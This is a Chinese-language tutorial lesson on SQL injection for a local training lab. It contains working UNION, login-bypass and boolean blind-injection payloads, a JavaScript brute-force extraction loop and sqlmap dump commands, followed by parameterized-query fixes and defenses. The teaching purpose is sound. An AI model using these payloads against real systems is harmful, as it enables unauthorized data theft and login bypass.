---
slug: sql-injection
title: SQL 注入：从入门到盲注
order: 6
level: 2
minutes: 28
tags: SQL 注入, UNION, 盲注, sqlmap, 参数化查询
summary: 从登录绕过、UNION 查询到布尔盲注，系统讲解 SQL 注入的分类、判断流程、SQLite/MySQL 差异与自动化脚本写法，并给出参数化修复范式。
---

## 根因只有一个：数据被当成了代码

当应用把用户输入拼进 SQL 语句，输入就不再是数据，而成了 SQL 语法的一部分：

```js
const sql = `SELECT id, name FROM products WHERE category = '${category}' AND visible = 1`;
db.prepare(sql).all();
```

攻击者输入 `hardware' OR '1'='1`，查询条件被改写，数据库返回了本不该返回的数据。修复方式不是过滤关键字，而是**参数化查询**：

```js
db.prepare('SELECT id, name FROM products WHERE category = ? AND visible = 1').all(category);
```

## 注入分类

| 类型 | 判断依据 | 利用方式 |
| --- | --- | --- |
| 联合查询（UNION） | 有回显位、列数匹配 | 直接把其他表的数据拼进结果 |
| 报错注入 | 错误信息回显 | 通过报错函数回显数据（MySQL 常见） |
| 布尔盲注 | 页面只返回真/假两种状态 | 逐字符条件判断 |
| 时间盲注 | 页面没有可见差异 | 条件为真时延迟响应 |
| 堆叠查询 | 驱动允许多语句 | 追加 UPDATE/INSERT（风险更高） |

## 第一步：确认注入点与上下文

以断界产品接口 `/api/products?category=hardware` 为例：

```bash
curl -s 'http://127.0.0.1:8401/api/products?category=hardware'
curl -s -G 'http://127.0.0.1:8401/api/products' --data-urlencode "category=hardware'"
```

- 单引号后返回 SQL 错误 → 很可能存在字符串型注入，且错误被回显。
- 返回空结果但没有报错 → 可能被过滤或错误被吞掉，需要用布尔条件验证。
- 反斜杠、双引号、括号也要尝试：不同上下文需要不同的闭合方式。

判断列数的常见方法：

```sql
' ORDER BY 1 -- 
' ORDER BY 2 -- 
' UNION SELECT NULL, NULL, NULL -- 
```

## 第二步：UNION 注入

原查询有 4 列：`id, name, price, tagline`。确认列数后，让目标数据落在页面会显示的列上：

```sql
hardware' UNION SELECT 999, value, 0, name FROM secrets WHERE name='union_flag' -- 
```

对应请求：

```bash
curl -s -G 'http://127.0.0.1:8401/api/products' \
  --data-urlencode "category=hardware' UNION SELECT 999, value, 0, name FROM secrets WHERE name='union_flag' -- "
```

要点：

- 注释符因数据库而异。SQLite / PostgreSQL / MySQL 常用 `-- `（注意空格）或 `#`（MySQL）。
- 列的类型需要兼容，但 SQLite 类型宽松，数字列放字符串常常也能通过。
- 如果结果被应用层过滤，尝试把数据放到不同列，或用字符串拼接、十六进制编码绕过关键字过滤。
- 不要盲猜表名：先枚举元数据。SQLite 用 `sqlite_master`，MySQL 用 `information_schema.tables`。

```sql
' UNION SELECT 1, name, 0, sql FROM sqlite_master WHERE type='table' -- 
```

## 第三步：登录绕过

登录查询：

```sql
SELECT id, username, role FROM users WHERE username = '$u' AND password = '$p'
```

输入用户名 `admin' -- `，密码任意，变成：

```sql
SELECT id, username, role FROM users WHERE username = 'admin' -- ' AND password = 'x'
```

`--` 之后全部被注释，条件只剩用户名。实际测试时要注意应用是否对输入做了 trim、转义或参数化；如果单引号被转义，尝试数字型、JSON 类型混淆或其他入口。

## 第四步：布尔盲注

当 UNION 结果被过滤、错误不回显时，页面可能仍然在“有结果/无结果”上存在差异。断界的 `blind-sqli` 只返回商品数量，可以用下面的条件判断：

```sql
hardware' AND substr((SELECT value FROM secrets WHERE name='blind_flag'),1,1)='F' -- 
```

如果返回了商品，说明条件为真；返回空数组说明为假。把字符位置和候选字符改为循环即可自动化：

```js
for (let i = 1; i <= 60; i++) {
  for (const ch of 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}-') {
    const payload = "hardware' AND substr((SELECT value FROM secrets WHERE name='blind_flag')," + i + ",1)='" + ch + "' -- ";
    const j = await (await fetch(base + encodeURIComponent(payload))).json();
    if (j.items && j.items.length > 0) { flag += ch; break; }
  }
}
```

优化思路：先用 `length()` 求长度，再用二分法或按 ASCII 区间缩小候选集；真实测试中还要控制请求量与速率。

## sqlmap 的正确打开方式

自动化工具可以节省枚举时间，但不能替代对注入点的理解。

```bash
# 先确认目标、参数与数据库类型
sqlmap -u 'http://TARGET/api/products?category=hardware' --batch --level=3 --risk=2 --dbs

# 指定库与表
sqlmap -u 'http://TARGET/api/products?category=hardware' --batch -D appdb -T secrets --dump

# 从 Burp 保存的请求读取（推荐，能完整保留 Cookie 与请求头）
sqlmap -r request.txt --batch --technique=BEUST --threads=4
```

`--risk=3` 可能触发更新或更激进的测试，可能破坏数据，默认不要使用。`--threads` 过高会放大请求量。

## 不同数据库的差异

| 特性 | SQLite | MySQL | PostgreSQL | SQL Server |
| --- | --- | --- | --- | --- |
| 注释 | `--` | `-- `、`#` | `--` | `--` |
| 元数据表 | `sqlite_master` | `information_schema` | `information_schema` | `sys.objects` |
| 字符串拼接 | `\|\|` | `CONCAT()` | `\|\|` | `+` |
| 延迟函数 | 无内置 sleep（可用递归 CTE） | `SLEEP()` | `pg_sleep()` | `WAITFOR DELAY` |
| 报错函数 | 有限 | `extractvalue()` 等 | 类型转换报错 | `convert()` |

## 防御与复测

- **唯一根本修复**：所有 SQL 使用参数化查询 / 预编译语句；表名、列名、排序方向等无法参数化的部分必须走白名单映射。
- 数据库账号最小权限：Web 账号不应能读 `mysql.user` 或任意业务表。
- 关闭详细错误回显，统一异常响应。
- 对异常查询模式、单引号频率与响应长度差异做监控。
- 复测：原 Payload 返回正常业务结果且不改变条件；尝试时间/布尔/编码变体仍不可利用。

完成 `sqli-login`、`sqli-union` 与 `blind-sqli` 三关，并在笔记中写出每个注入点的上下文、闭合方式、使用的注释符与修复后的参数化代码。
